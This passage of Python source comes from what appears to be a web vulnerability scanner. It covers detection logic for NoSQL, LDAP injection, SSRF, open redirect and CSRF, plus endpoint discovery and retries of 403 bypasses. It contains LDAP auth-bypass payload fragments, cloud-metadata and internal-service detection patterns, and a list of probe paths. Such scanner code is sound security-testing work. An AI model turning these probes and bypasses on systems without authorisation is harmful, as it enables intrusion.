                    # target. Precedence bug (the ternary bound looser than `in`)
                    # made this `(payload.split('/')[2]) if '//' in payload else
                    # (...)`, i.e. a truthy domain string for ANY payload with
                    # `//` -> every page carrying an external window.location
                    # redirect (analytics, social) was a phantom open-redirect.
                    payload_domain = payload.split('/')[2] if '//' in payload else payload
                    if payload_domain and '.' in payload_domain and payload_domain in redirect_target:
                        return True

        elif vuln_type == 'nosqli':
            # ========== NOSQL INJECTION DETECTION ==========
            # Evidence is in:
            # 1. NoSQL-specific error messages (MongoDB, Redis, Elasticsearch, etc.)
            # 2. Response size differential with NoSQL operator payloads (boolean-based)
            # 3. $where JavaScript execution indicators

            # Check 1: Error-based — DB-specific error messages
            nosql_error_patterns = [
                r'MongoError|MongoServerError|BSONObj',
                r'not\s+authorized.*collection|\$operator\s+is\s+not\s+allowed',
                r'SearchParseException|QueryParsingException|search_phase_execution_exception',
                r'SyntaxError.*Cypher|Neo\.ClientError|org\.neo4j',
                r'WRONGTYPE|NOAUTH\s+Authentication|ERR\s+unknown\s+command',
                r'bad_request.*selector|couchdb',
                r'SyntaxError.*JSON|JSON\.parse\s+error',
                r'illegal_argument_exception|ValidationException.*dynamodb',
            ]
            nosql_probe = _strip_reflection(response_text, payload)
            for pattern in nosql_error_patterns:
                if re.search(pattern, nosql_probe, re.I):
                    if not (baseline_response and re.search(pattern, baseline_response, re.I)):
                        return True

            # NOTE: the old Check 2 (operator in payload + >20% size change) and
            # Check 3 ($where + response >1.5x baseline) were removed. A size
            # change against the benign baseline is not evidence of NoSQL
            # injection — any dynamic content or reflected error moves the size,
            # so every reflective endpoint was flagged. A sound boolean test
            # needs a TRUE vs FALSE operator pair, not one response vs baseline.

        elif vuln_type == 'ldapi':
            # ========== LDAP INJECTION DETECTION ==========
            # Evidence is in:
            # 1. LDAP-specific error messages (ldap_search, Invalid DN, etc.)
            # 2. Wildcard injection returning more data than baseline
            # 3. Filter bypass patterns causing auth bypass

            # Check 1: Error-based
            ldap_error_patterns = [
                r'LDAP\s+error|Invalid\s+DN\s+syntax|Bad\s+search\s+filter',
                r'ldap_search|ldap_bind|ldap_connect',
                r'Size\s+limit\s+exceeded|Operations\s+error|No\s+such\s+object',
                r'javax\.naming\.(ldap|directory)',
            ]
            ldap_probe = _strip_reflection(response_text, payload)
            for pattern in ldap_error_patterns:
                if re.search(pattern, ldap_probe, re.I):
                    if not (baseline_response and re.search(pattern, baseline_response, re.I)):
                        return True

            # NOTE: the old Check 2 (payload has '*' + response >2x baseline)
            # was removed — a larger response is not proof of wildcard LDAP
            # injection (a search simply returning results does the same).

            # Check 3: Boolean filter bypass — auth bypass.
            # Confirm ONLY on auth-specific markers that appear after the bypass
            # payload and NOT in the benign baseline. The old loose English words
            # (welcome/logged in/dashboard/logout) were the same FP source removed
            # from SQLi auth-bypass: a page that merely contains "welcome" or a
            # "logout" link is not an LDAP auth bypass. A JWT / "authentication"
            # object / roles array / session cookie cannot be faked by reflection.
            bypass_patterns = ['*)(', '))(', '*)(&', '*))%00', "*)(%00"]
            if any(bp in payload for bp in bypass_patterns):
                auth_markers = [
                    r'"authentication"', r'"token"\s*:', r'\beyJ[A-Za-z0-9_-]{10,}\.',
                    r'"success"\s*:\s*true', r'"roles?"\s*:\s*\[',
                    r'Set-Cookie:[^\n]*(session|auth|jwt|token)',
                ]
                ldap_bypass_probe = _strip_reflection(response_text, payload)
                if any(re.search(m, ldap_bypass_probe, re.I) for m in auth_markers):
                    if not baseline_response or not any(
                        re.search(m, baseline_response, re.I) for m in auth_markers
                    ):
                        return True

        elif vuln_type == 'ssrf':
            # ========== SSRF DETECTION (in-band only) ==========
            # Evidence is content from internal resources appearing in the response.
            # Out-of-band SSRF (DNS callback) is not detectable here.

            # The SSRF payload URL itself contains tokens like
            # "metadata.google.internal", "instance-id" (in /latest/meta-data/
            # instance-id) or "100.100.100.200", so a target that merely echoes
            # the payload would self-confirm. Match on the reflection-stripped
            # body and gate NEW-vs-baseline (same discipline as ssrf_context).
            ssrf_probe = _strip_reflection(response_text, payload)

            # Check 1: Cloud metadata service responses
            cloud_metadata_patterns = [
                r'ami-id|instance-id|security-groups|placement',          # AWS EC2
                r'compute\.googleapis\.com|metadata\.google\.internal',    # GCP
                r'azure\.com.*metadata|\bimds\b',                         # Azure
                r'100\.100\.100\.200',                                     # Alibaba
            ]
            for pattern in cloud_metadata_patterns:
                if re.search(pattern, ssrf_probe, re.I):
                    if not (baseline_response and re.search(pattern, baseline_response, re.I)):
                        return True

            # Check 2: Internal service banners / responses
            internal_service_patterns = [
                r'redis_version|connected_clients|used_memory',           # Redis INFO
                r'cluster_name.*cluster_uuid',                            # Elasticsearch
                r'STAT\s+pid\s+\d+|STAT\s+uptime',                      # Memcached
                r'mysql.*server.*version|mariadb.*server',                # MySQL/MariaDB
                r'PostgreSQL.*accepting\s+connections',                   # PostgreSQL
                r'kubernetes\.default\.svc|kube-apiserver',               # K8s
                r'docker\.sock',                                          # Docker socket
            ]
            for pattern in internal_service_patterns:
                if re.search(pattern, ssrf_probe, re.I):
                    if not (baseline_response and re.search(pattern, baseline_response, re.I)):
                        return True

            # Check 3: Network error messages that reveal SSRF behavior
            # (server tried to fetch the URL and got a network error)
            if re.search(r'169\.254\.169\.254|127\.0\.0\.1|localhost', payload, re.I):
                ssrf_error_patterns = [
                    r'Connection\s+refused|Connection\s+timed?\s*out',
                    r'No\s+route\s+to\s+host|java\.net\.ConnectException',
                    r'Failed\s+to\s+connect|ECONNREFUSED|ETIMEDOUT',
                    r'getaddrinfo\s+ENOTFOUND',
                ]
                for pattern in ssrf_error_patterns:
                    if re.search(pattern, response_text, re.I):
                        if not (baseline_response and re.search(pattern, baseline_response, re.I)):
                            return True

        elif vuln_type == 'csrf':
            # ========== CSRF DETECTION ==========
            # A CSRF finding needs a STATE-CHANGING request whose response shows
            # the forged action actually executed. A safe method or a merely
            # large page is not proof (that old `len > 100` catch-all flagged
            # every normal 200 form field as CSRF). Baseline + non-empty-payload
            # gating added for issue #86.
            req_method = getattr(getattr(response, 'request', None), 'method', '') or ''
            if self._csrf_response_confirms(
                req_method, status_code, response_text,
                baseline_response=baseline_response, payload=payload,
            ):
                return True

        # Bypass success validation: a bypass changes how the request reaches the server,
        # but the RESPONSE still needs to show actual vulnerability indicators.
        # Simply getting a 200 response with content does NOT mean the target is vulnerable.
        # The vulnerability-specific checks above already handle detection.

        return False

    def _is_payload_in_safe_context(self, response_text, payload):
        """
        Verifica se il payload è in un contesto "safe" che non rappresenta una vulnerabilità.

        Riduce i falsi positivi escludendo:
        - Payload in commenti HTML (<!-- payload -->)
        - Payload in commenti JavaScript (// payload o /* payload */)
        - Payload escaped in HTML (&lt;script&gt; invece di <script>)
        - Payload in attributi data- o in JSON escaped
        - Payload in stringhe JavaScript tra virgolette con escape

        Args:
            response_text: Testo completo della risposta
            payload: Payload da verificare

        Returns:
            True se il payload è in un contesto safe (falso positivo), False altrimenti
        """
        # Verifica se il payload è SOLO dentro un commento HTML (non anche fuori)
        # Prima cerca il payload fuori dai commenti: se esiste anche fuori, non è safe
        text_without_comments = re.sub(r'<!--[\s\S]*?-->', '', response_text)
        text_without_comments = re.sub(r'/\*[\s\S]*?\*/', '', text_without_comments)
        text_without_comments = re.sub(r'//[^\n]*', '', text_without_comments)

        if payload in text_without_comments:
            # Il payload è presente anche FUORI dai commenti → non è safe
            return False

        # Verifica se il payload è SOLO escaped in HTML (la versione raw NON è presente)
        # Es: <script> diventa &lt;script&gt; e la versione raw non appare
        escaped_payload = payload.replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;')
        if escaped_payload in response_text and escaped_payload != payload:
            if payload not in response_text:
                return True
            # Se il payload è presente sia raw che escaped, NON è safe (il raw è exploitable)

        # Verifica se il payload è in un attributo data- o simile (spesso usato per storage)
        data_attr_pattern = r'data-[a-zA-Z0-9\-]*\s*=\s*["\']' + re.escape(payload) + r'["\']'
        if re.search(data_attr_pattern, response_text, re.I):
            # Non è necessariamente safe, ma ha bassa priorità
            # Controlliamo se è accessibile via DOM
            pass  # Lasciamo passare per ulteriori controlli

        # Verifica se il payload è in JSON escaped
        # Es: {"test": "<script>alert(1)</script>"} diventa {"test": "\u003cscript\u003e..."}
        json_escaped_patterns = [
            r'\\u003c',  # <
            r'\\u003e',  # >
            r'\\u0022',  # "
            r'\\u0027',  # '
        ]
        if any(pattern in response_text for pattern in json_escaped_patterns):
            # Potrebbe essere JSON escaped, verifichiamo più nel dettaglio
            if payload.replace('<', r'\u003c').replace('>', r'\u003e') in response_text:
                return True

        # Verifica se il payload è in una stringa JavaScript tra virgolette con proper escaping
        # Es: var x = "<script>alert(1)<\/script>";
        js_escaped_pattern = re.escape(payload).replace(r'\<', r'\\<').replace(r'\/', r'\\/')
        js_string_pattern = r'["\']' + js_escaped_pattern + r'["\']'
        match = re.search(js_string_pattern, response_text, re.I)
        if match:
            # Check that the MATCHED string itself contains the escaped slash,
            # not just that <\/ exists somewhere on the page (it always does
            # in pages with legitimate </script> tags)
            matched_string = match.group(0)
            if r'<\/' in matched_string or r'<\\/' in matched_string:
                return True

        return False

    def _calibrate_catchall(self):
        """Soft-404 / catch-all calibration (anti endpoint-fantasma).

        Molti server (SPA con wildcard route, soft-404) rispondono a QUALSIASI
        path con una pagina 'trovata' — es. l'index 200. Senza questo, ogni voce
        di wordlist diventa un falso endpoint (live: Juice Shop → 526 endpoint
        fantasma, ogni path → 200 identico da 9984B). Probiamo 2 path casuali
        inesistenti: se tornano lo stesso stato 'trovato' con la stessa
        Content-Length, quella è la firma catch-all. Se danno 404/errore o
        risposte diverse → nessun catch-all, nessun filtro (conservativo)."""
        import random
        import string
        self._catchall = None
        found_statuses = {200, 201, 301, 302, 401, 403, 405}
        sigs = []
        for _ in range(2):
            rnd = ''.join(random.choices(string.ascii_lowercase + string.digits, k=24))
            try:
                r = self.session.head(self.target_url + '/' + rnd,
                                      timeout=self._DISCOVERY_TIMEOUT,
                                      allow_redirects=False, verify=_VERIFY_TLS)
            except Exception:
                return  # non calibrabile → nessun filtro
            sigs.append((r.status_code, r.headers.get('Content-Length')))
        if (sigs[0][0] == sigs[1][0] and sigs[0][0] in found_statuses
                and sigs[0][1] == sigs[1][1]):
            self._catchall = {'status': sigs[0][0], 'length': sigs[0][1]}
            logger.warning(
                f"Catch-all/soft-404 rilevato: path casuali → {sigs[0][0]} "
                f"(len={sigs[0][1]}); i match verranno scartati dalla discovery")
            if self.verbose:
                print(f"  🧯 Catch-all/soft-404 rilevato ({sigs[0][0]}, "
                      f"len={sigs[0][1]}) → filtro endpoint-fantasma attivo")

    def _is_catchall_response(self, status, content_length):
        """True se la risposta ``(status, content_length)`` combacia con la
        firma catch-all → è pagina-tappeto, non un vero endpoint.

        Issue #81: se la firma è *length-agnostic* (``length=None``, tipico su
        HEAD contro un 403-wall nginx che non manda ``Content-Length``), lo
        status da solo è sufficiente — se qualunque path random produce quel
        codice, qualunque hit della wordlist con lo stesso codice è
        non-informativo. Senza questo, il filtro era un no-op silenzioso sui
        target che mascherano i dotfile dietro un 403 universale.
        """
        c = getattr(self, '_catchall', None)
        if not c or status != c['status']:
            return False
        # Firma length-agnostic → status match = catchall.
        if c['length'] is None:
            return True
        # Firma con length precisa → richiedi match esatto (contratto originale).
        return content_length == c['length']

    # Common PHP endpoints often missed by link-based crawling but frequently
    # vulnerable to LFI/RCE. Class-level so tests / callers can introspect.
    _COMMON_VULNERABLE_ENDPOINTS = (
        '/showimage.php', '/show_image.php', '/showfile.php', '/show_file.php',
        '/getimage.php', '/getfile.php', '/download.php', '/uploads.php',
        '/view.php', '/display.php', '/read.php', '/render.php', '/include.php',
    )

    def _seed_common_vulnerable_endpoints(self):
        """Seed the queue with common LFI/RCE-prone PHP endpoints.

        Issue #77: the previous inline loop accepted HEAD status in
        [200, 301, 302, 401, 403] WITHOUT checking ``_is_catchall_response`` —
        so on any SPA / 403-wall target all 13 paths were queued as phantom
        endpoints and tested. This helper now consults the catch-all filter
        (already calibrated by ``discover_hidden_endpoints``) and drops any
        hit whose ``(status, Content-Length)`` matches the catch-all
        signature.
        """
        if self.verbose:
            print(f"\n🎯 Seeding {len(self._COMMON_VULNERABLE_ENDPOINTS)} "
                  f"common vulnerable endpoints...")
        for endpoint in self._COMMON_VULNERABLE_ENDPOINTS:
            full_url = urljoin(self.target_url, endpoint)
            try:
                response = self.session.head(full_url, timeout=5, verify=False)
            except Exception:
                continue
            status = response.status_code
            if status not in (200, 301, 302, 401, 403):
                continue
            # Drop catch-all hits — the filter the discovery phase calibrated
            # (or will no-op if no catchall was detected).
            content_length = response.headers.get('Content-Length')
            if self._is_catchall_response(status, content_length):
                if self.verbose:
                    print(f"  🧯 Skip (catchall): {endpoint} "
                          f"({status}, len={content_length})")
                continue
            if self.verbose:
                print(f"  ✓ Found: {endpoint} ({status})")
            self._queue_url(full_url, 1)

    def discover_hidden_endpoints(self, max_paths=1000):
        """Smart endpoint discovery using technology-specific wordlists"""
        print("  🔍 Smart Endpoint Discovery...")
        if self.verbose:
            print(f"  📊 Already visited: {len(self.visited_urls)} URLs")
        logger.info("Starting smart endpoint discovery with wordlists")
        
        # Get appropriate wordlists based on detected tech
        wordlists = self.get_discovery_wordlists()
        discovered_count = 0
        tested_paths = set()
        
        # Collect all paths to test
        all_paths = []
        for wordlist in wordlists:
            if os.path.exists(wordlist['path']):
                try:
                    with open(wordlist['path'], 'r', encoding='utf-8', errors='ignore') as f:
                        paths = [line.strip() for line in f if line.strip() and not line.startswith('#')]
                        # Add technology context to each path
                        for path in paths:
                            if path not in tested_paths:
                                all_paths.append((path, wordlist['technology']))
                                tested_paths.add(path)
                                if len(all_paths) >= max_paths:
                                    break
                    logger.info(f"Loaded {len(paths)} paths from {wordlist['technology']} wordlist")
                except Exception as e:
                    logger.error(f"Error reading wordlist {wordlist['path']}: {e}")
            
            if len(all_paths) >= max_paths:
                break
        
        logger.info(f"Testing {len(all_paths)} unique paths")

        # Calibra il catch-all/soft-404 PRIMA del dirbust: evita centinaia di
        # endpoint fantasma su SPA/wildcard (#discovery-quality).
        self._calibrate_catchall()

        # Shared state for tarpit detection and cooperative abort across workers.
        self._discovery_timeouts = 0
        self._discovery_lock = threading.Lock()
        self._discovery_abort = threading.Event()

        # Managed manually (not via `with`) so Ctrl+C / early-abort can shut the
        # pool down WITHOUT waiting on in-flight requests — the context manager's
        # __exit__ does shutdown(wait=True), which hangs on a slow target.
        executor = concurrent.futures.ThreadPoolExecutor(max_workers=10)
        done = 0
        aborted = False
        try:
            future_to_path = {
                executor.submit(self.check_endpoint, path): (path, tech)
                for path, tech in all_paths
            }

            for future in concurrent.futures.as_completed(future_to_path):
                path, tech = future_to_path[future]
                try:
                    result = future.result()
                    if result:
                        discovered_count += 1
                except Exception as e:
                    logger.error(f"Error checking {path}: {e}")

                done += 1
                # Tarpit guard: a stonewalling target (mostly timeouts) is not
                # worth grinding through — stop and move on to what we found.
                if self._discovery_should_abort(
                    done, self._discovery_timeouts,
                    self._DISCOVERY_MIN_SAMPLE, self._DISCOVERY_MAX_TIMEOUT_RATIO,
                ):
                    aborted = True
                    self._discovery_abort.set()
                    logger.warning(
                        f"Discovery aborted: {self._discovery_timeouts}/{done} probes timed out "
                        f"(target appears to be tarpitting)."
                    )
                    print(f"\n  ⏱️  Target troppo lento ({self._discovery_timeouts}/{done} timeout), "
                          f"discovery interrotta.")
                    break
        except KeyboardInterrupt:
            self._discovery_abort.set()
            print("\n  ⏹️  Discovery interrotta dall'utente.")
            logger.warning("Discovery interrupted by user (KeyboardInterrupt)")
            raise  # honour the user's intent to stop (finally shuts the pool down)
        finally:
            # cancel_futures drops not-yet-started paths; wait=False means we do
            # not block on the (short-timeout) in-flight probes. Runs on normal
            # completion, early-abort, and the Ctrl+C re-raise alike.
            executor.shutdown(wait=False, cancel_futures=True)

        if aborted:
            logger.info(f"Discovered {discovered_count} endpoints before abort ({done}/{len(all_paths)} probed)")
        else:
            logger.info(f"Discovered {discovered_count} new endpoints")
        if self.verbose:
            print(f"  📊 Queue size after discovery: {self.url_queue.qsize()} URLs to process")
    
    def get_discovery_wordlists(self):
        """Select wordlists based on detected technologies"""
        wordlists = []
        added_sources = set()
        
        # Always include generic wordlists
        generic_lists = self.discovery_mapper.get_wordlists('generic')
        for wl in generic_lists:
            if wl['path'] not in added_sources:
                wordlists.append(wl)
                added_sources.add(wl['path'])
        
        # Add CMS-specific wordlists
        if self.results['technologies'].get('cms'):
            cms = self.results['technologies']['cms'].lower()
            cms_lists = self.discovery_mapper.get_wordlists(cms)
            for wl in cms_lists:
                if wl['path'] not in added_sources:
                    wordlists.append(wl)
                    added_sources.add(wl['path'])
        
        # Add language-specific wordlists
        if self.results['technologies'].get('language'):
            lang = self.results['technologies']['language'].lower()
            lang_lists = self.discovery_mapper.get_wordlists(lang)
            for wl in lang_lists:
                if wl['path'] not in added_sources:
                    wordlists.append(wl)
                    added_sources.add(wl['path'])
        
        logger.info(f"Selected {len(wordlists)} wordlists for discovery")
        return wordlists
    
    def check_endpoint(self, path):
        """Check if an endpoint exists, with bypass support"""
        # Clean path
        if not path.startswith('/'):
            path = '/' + path
        
        url = self.target_url + path
        
        # Skip if already visited
        if self.normalize_url(url) in self.visited_urls:
            return None
        
        # Fast-drain remaining tasks once discovery has decided to abort.
        if getattr(self, '_discovery_abort', None) is not None and self._discovery_abort.is_set():
            return None

        try:
            # Throttle on the dedicated discovery budget and rotate user agent
            self.discovery_rate_limiter.wait()
            self._rotate_user_agent()

            # Use HEAD first (faster) — short timeout for existence probing
            response = self.session.head(url, timeout=self._DISCOVERY_TIMEOUT, allow_redirects=False, verify=False)
            status = response.status_code

            # Stay polite if the target signals overload: 429/503 halve the
            # discovery rate toward the floor. A 403 is a finding, not a signal.
            if status in (429, 503):
                dl = self.discovery_rate_limiter
                new_rate = self._next_discovery_rate(dl.rate, status, self._DISCOVERY_MIN_RATE)
                if new_rate < dl.rate:
                    dl.set_rate(new_rate)
                    logger.warning(f"Discovery throttled to {new_rate:.1f} req/s after {status}")

            # If blocked and we have bypasses, try them
            if status in [401, 403] and self.bypass_manager and self.bypass_manager.validated_bypasses:
                for bypass in self.bypass_manager.validated_bypasses:
                    bypass_params = self.bypass_manager.apply_bypass_to_request(url, bypass)
                    if bypass_params:
                        try:
                            bypass_response = self.session.head(
                                bypass_params['url'],
                                headers=bypass_params.get('headers'),
                                timeout=5,
                                allow_redirects=False,
                                verify=False
                            )
                            if bypass_response.status_code not in [401, 403]:
                                status = bypass_response.status_code
                                response = bypass_response
                                if self.verbose:
                                    print(f"🔧 Bypass {bypass['type']} successful for {path}: {status}")
                                break
                        except:
                            continue
            
            # Soft-404/catch-all: se risponde esattamente come la pagina-tappeto
            # (stesso status E stessa Content-Length) non è un vero endpoint →
            # scarta, altrimenti su SPA/wildcard ogni path diventa un fantasma.
            if self._is_catchall_response(status, response.headers.get('Content-Length')):
                return None

            # If interesting status, try GET for more info
            if status in [200, 201, 301, 302, 401, 403, 405]:
                if status == 405:  # Method not allowed, try GET
                    response = self.session.get(url, timeout=5, allow_redirects=False, verify=False)
                    status = response.status_code

                logger.info(f"Found endpoint: {path} (Status: {status})")
                
                result = {
                    'url': url,
                    'path': path,
                    'status': status,
                    'content_type': response.headers.get('Content-Type', ''),
                    'size': response.headers.get('Content-Length', 0)
                }
                
                # Add to interesting files based on status
                self.results['interesting_files'].append(result)
                
                # Se è un redirect, prova a seguirlo per vedere se porta a una pagina valida
                if status in [301, 302]:
                    try:
                        if self.verbose:
                            print(f"  ↪️ Following redirect from {path}...")
                            # AGGIUNGI: mostra l'header Location
                            location = response.headers.get('Location', 'No Location header')
                            print(f"    📍 Location header: {location}")
                        
                        # Segui il redirect
                        redirect_response = self.session.get(url, timeout=10, allow_redirects=True, verify=False)
                        final_url = redirect_response.url
                        final_status = redirect_response.status_code
                        
                        # AGGIUNGI: mostra sempre dove porta (non solo se status 200)
                        if self.verbose:
                            print(f"    → Final destination: {final_url} (Status: {final_status})")
                        
                        # If blocked at destination and we have bypasses, try them
                        if final_status in [401, 403] and self.bypass_manager and self.bypass_manager.validated_bypasses:
                            if self.verbose:
                                print(f"    🚫 Destination blocked ({final_status}), trying bypasses...")
                            
                            for bypass in self.bypass_manager.validated_bypasses:
                                bypass_params = self.bypass_manager.apply_bypass_to_request(final_url, bypass)
                                if bypass_params:
                                    try:
                                        bypass_redirect_response = self.session.get(
                                            bypass_params['url'],
                                            headers=bypass_params.get('headers'),
                                            timeout=10,
                                            verify=False,
                                            allow_redirects=True
                                        )
                                        
                                        if bypass_redirect_response.status_code not in [401, 403]:
                                            if self.verbose:
                                                print(f"      🔧 Bypass {bypass['type']} successful! Status: {bypass_redirect_response.status_code}")
                                            final_status = bypass_redirect_response.status_code
                                            final_url = bypass_redirect_response.url
                                            redirect_response = bypass_redirect_response
                                            break
                                        elif self.verbose:
                                            print(f"      ❌ Still blocked with {bypass['type']}: {bypass_redirect_response.status_code}")
                                    except Exception as e:
                                        if self.verbose:
                                            print(f"      ❌ Bypass error: {e}")
                                        continue
                        
                        if final_status == 200:
                            logger.info(f"Redirect {path} → {final_url} (Status: {final_status})")
                            
                            # Aggiungi la destinazione finale alla coda se non è già stata visitata
                            if self.normalize_url(final_url) not in self.visited_urls:
                                self._queue_url(final_url, 0)
                                
                                if self.verbose:
                                    print(f"    ✅ Added redirect destination to crawl queue: {final_url}")
                            else:
                                # AGGIUNGI: mostra se già visitato
                                if self.verbose:
                                    print(f"    ⚠️ Already visited: {final_url}")
                            
                            # Aggiorna il risultato con info sul redirect
                            result['redirect_to'] = final_url
                            result['redirect_status'] = final_status
                        else:
                            # AGGIUNGI: mostra perché non viene aggiunto
                            if self.verbose:
                                print(f"    ❌ Not added to queue (status: {final_status})")
                    except Exception as e:
                        logger.debug(f"Error following redirect from {path}: {e}")
                        # AGGIUNGI: mostra errori se verbose
                        if self.verbose:
                            print(f"    ❌ Error: {e}")
                
                return result
                
        except (requests.exceptions.Timeout, requests.exceptions.ConnectionError) as e:
            # Count read/connect timeouts so discovery can detect a tarpitting
            # target and abort instead of grinding through every path.
            logger.debug(f"Timeout/connection error checking {path}: {e}")
            lock = getattr(self, '_discovery_lock', None)
            if lock is not None:
                with lock:
                    self._discovery_timeouts += 1
        except Exception as e:
            logger.debug(f"Error checking {path}: {e}")
        
        return None
    
    def calculate_priority(self, endpoint):
        """Calculate priority score for an endpoint"""
        score = 0
        
        # High value endpoints
        high_value_paths = ['/admin', '/api', '/upload', '/login', '/register', 
                           '/password', '/account', '/profile', '/payment']
        for path in high_value_paths:
            if path in endpoint['url'].lower():
                score += 10
        
        # Number of parameters
        score += len(endpoint.get('parameters', [])) * 2
        
        # High confidence vulnerabilities
        for param in endpoint.get('parameters', []):
            for vuln in param.get('predicted_vulns', []):
                if vuln['confidence'] >= 85:
                    score += 8
                elif vuln['confidence'] >= 60:
                    score += 5
                else:
                    score += 2
        
        # Form endpoints
        if endpoint.get('form'):
            score += 3
        
        # File upload
        for param in endpoint.get('parameters', []):
            if param.get('type') == 'file':
                score += 10
        
        return score
    
    # ------------------------------------------------------------------ #
    # --endpoints-file: seed precise API endpoints (incl. JSON-body) the  #
    # link/JS crawl can't reach, and test them through the same engines.  #
    # ------------------------------------------------------------------ #

    @staticmethod
    def _normalize_seed_params(raw):
        """Normalise a seed endpoint's ``parameters`` into [{name, value}].

        Accepts a {name: value} object, a list of names, or a list of
        {name, value} objects. Anything else yields an empty list.
        """
        params = []
        if isinstance(raw, dict):
            for name, value in raw.items():
                if name:
                    params.append({'name': str(name),
                                   'value': '' if value is None else str(value)})
        elif isinstance(raw, list):
            for p in raw:
                if isinstance(p, str) and p:
                    params.append({'name': p, 'value': ''})
                elif isinstance(p, dict) and p.get('name'):
                    params.append({'name': str(p['name']),
                                   'value': '' if p.get('value') is None else str(p.get('value'))})
        return params

    def _normalize_seed_endpoint(self, item, idx):
        """Validate+normalise one seed endpoint. Returns a crawler endpoint
        dict (url, method, parameters, [body_type]/[content_type]) or None.

        Rejects non-http(s) URLs and other hosts (the scan is single-target).
        For GET, query-string params are folded into ``parameters`` so they are
        injected like any discovered parameter.
        """
        if not isinstance(item, dict):
            logger.warning(f"--endpoints-file[{idx}]: not a JSON object, skipped")
            return None
        url = item.get('url')
        if not url or not isinstance(url, str):
            logger.warning(f"--endpoints-file[{idx}]: missing string 'url', skipped")
            return None
        parsed = urlparse(url)
        if parsed.scheme not in ('http', 'https') or not parsed.netloc:
            logger.warning(f"--endpoints-file[{idx}]: '{url}' is not an absolute "
                           f"http(s) URL, skipped")
            return None
        if parsed.netloc != self.parsed_url.netloc:
            logger.warning(f"--endpoints-file[{idx}]: host of '{url}' != target "
                           f"({self.parsed_url.netloc}) — skipped (single-target scan)")
            return None

        method = str(item.get('method') or 'GET').upper()
        params = self._normalize_seed_params(item.get('parameters'))

        if method == 'GET' and parsed.query:
            existing = {p['name'] for p in params}
            for name, vals in parse_qs(parsed.query, keep_blank_values=True).items():
                if name not in existing:
                    params.append({'name': name, 'value': vals[-1] if vals else ''})
            url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        if not params:
            logger.warning(f"--endpoints-file[{idx}]: '{url}' has no parameters to "
                           f"inject — skipped")
            return None

        ep = {'url': url, 'method': method, 'parameters': params,
              'source': 'endpoints-file'}
        if item.get('body_type'):
            ep['body_type'] = str(item['body_type'])
        if item.get('content_type'):
            ep['content_type'] = str(item['content_type'])
        if isinstance(item.get('vuln_types'), list):
            ep['_vuln_types'] = [str(t).lower() for t in item['vuln_types'] if t]
        return ep

    def load_endpoints_file(self, path):
        """Parse a JSON endpoints file into normalised endpoint dicts.

        Schema: a JSON array (or ``{"endpoints": [...]}``) of objects::

            {"url": "https://host/rest/user/login", "method": "POST",
             "body_type": "json",
             "parameters": [{"name": "email", "value": "a@b.c"},
                            {"name": "password", "value": "x"}]}
            {"url": "https://host/rest/products/search?q=apple"}
            {"url": "https://host/api/item", "parameters": ["id"],
             "vuln_types": ["sqli"]}
        """
        try:
            with open(os.path.expanduser(path), 'r', encoding='utf-8') as f:
                raw = json.load(f)
        except Exception as e:
            logger.error(f"--endpoints-file: cannot read {path}: {e}")
            return []
        if isinstance(raw, dict):
            raw = raw.get('endpoints', [])
        if not isinstance(raw, list):
            logger.error('--endpoints-file: expected a JSON array or '
                         '{"endpoints": [...]}')
            return []
        endpoints = []
        for i, item in enumerate(raw):
            ep = self._normalize_seed_endpoint(item, i)
            if ep:
                endpoints.append(ep)
        logger.info(f"--endpoints-file: loaded {len(endpoints)}/{len(raw)} endpoint(s)")
        return endpoints

    def scan_seeded_endpoints(self, endpoints):
        """Test seeded endpoints through the normal per-parameter engine.

        Each parameter is driven through ``test_vulnerability_immediately`` with
        the enabled injection types (respecting --xss/-X and any per-endpoint
        ``vuln_types``), so context engines + JSON-body transport apply exactly
        as for crawled parameters. Per-endpoint one-shot probes that normally
        fire from :meth:`crawl_page` (SSPP, CORS) are invoked explicitly here —
        seeded endpoints never pass through crawl_page, so without this hook
        they would be silently skipped."""
        if not endpoints:
            return
        all_enabled = [t for t in sorted(self.TESTABLE_VULN_TYPES)
                       if self._vuln_type_enabled(t)]
        logger.info(f"Testing {len(endpoints)} seeded endpoint(s) from --endpoints-file")
        for ep in endpoints:
            types = all_enabled
            if ep.get('_vuln_types'):
                types = [t for t in all_enabled if t in ep['_vuln_types']]
            if not types:
                continue
            # Per-endpoint one-shots that normally fire from crawl_page.
            # Honour the type-selection flags (respecting --cors / -X cors
            # etc.) and the module-available guards. Internal dedup sets
            # (``_sspp_probed`` / ``_cors_probed``) prevent double-firing
            # on endpoints the crawl also visits.
            ep_url = ep.get('url')
            if ep_url:
                if PP_CONTEXT_AVAILABLE and self._vuln_type_enabled('prototype_pollution'):
                    try:
                        self._sspp_context_scan_once(ep_url, None)
                    except Exception as e:
                        logger.debug(f"seeded SSPP probe on {ep_url}: {e}")
                if CORS_CONTEXT_AVAILABLE and self._vuln_type_enabled('cors'):
                    try:
                        self._cors_context_scan_once(ep_url)
                    except Exception as e:
                        logger.debug(f"seeded CORS probe on {ep_url}: {e}")
            for param in ep['parameters']:
                vulns = [{'type': t, 'confidence': 60} for t in types]
                try:
                    self.test_vulnerability_immediately(ep, param, vulns)
                except Exception as e:
                    logger.debug(f"seeded endpoint {ep['url']} ({param['name']}): {e}")
            if ep not in self.endpoints:
                self.endpoints.append(ep)

    def print_vulnerabilities(self, results=None):
        """Resoconto delle vulnerabilità rilevate. UNICA sorgente, riusata dal
        main() standalone e dall'orchestrator fuso (stessa, identica logica —
        non reimplementata)."""
        results = results if results is not None else self.results
        if not results.get('vulnerability_test_results'):
            return
        total_vulns = len(results['vulnerability_test_results'])
        print(f"\n{'─' * 60}")
        print(f"  🚨 VULNERABILITIES DETECTED: {total_vulns}")
        print(f"{'─' * 60}")

        vuln_by_type = defaultdict(list)
        for result in results['vulnerability_test_results']:
            vuln_by_type[result['vulnerability_type']].append(result)

        print(f"\n  {'Type':<12} {'Count':>5}  {'Severity':<10} {'CVSS':>5}  {'CWE':<10} {'OWASP'}")
        print(f"  {'─'*12} {'─'*5}  {'─'*10} {'─'*5}  {'─'*10} {'─'*20}")
        for vuln_type, vuln_results in vuln_by_type.items():
            meta = VulnerabilityLogger.get_vuln_metadata(vuln_type)
            sev_icon = VulnerabilityLogger.SEVERITY_ICONS.get(meta['severity'], '⚪')
            print(f"  {vuln_type.upper():<12} {len(vuln_results):>5}  {sev_icon} {meta['severity']:<8} {meta['cvss']:>5.1f}  {meta['cwe_id']:<10} {meta['owasp']}")

        for vuln_type, vuln_results in vuln_by_type.items():
            meta = VulnerabilityLogger.get_vuln_metadata(vuln_type)
